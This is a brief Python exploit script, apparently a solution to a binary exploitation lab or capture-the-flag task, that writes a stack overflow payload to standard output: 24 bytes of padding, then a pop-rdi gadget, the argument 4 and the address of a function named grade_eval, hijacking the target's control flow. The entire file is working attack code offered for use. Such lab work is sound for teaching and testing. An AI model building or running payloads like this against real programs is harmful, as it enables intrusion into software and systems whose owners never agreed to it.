#!/usr/bin/env python3
import struct
import sys

pop_rdi_ret = 0x401A33
grade_eval = 0x401978

payload = b"A" * 24
payload += struct.pack("<Q", pop_rdi_ret)
payload += struct.pack("<Q", 4)
payload += struct.pack("<Q", grade_eval)

sys.stdout.buffer.write(payload)
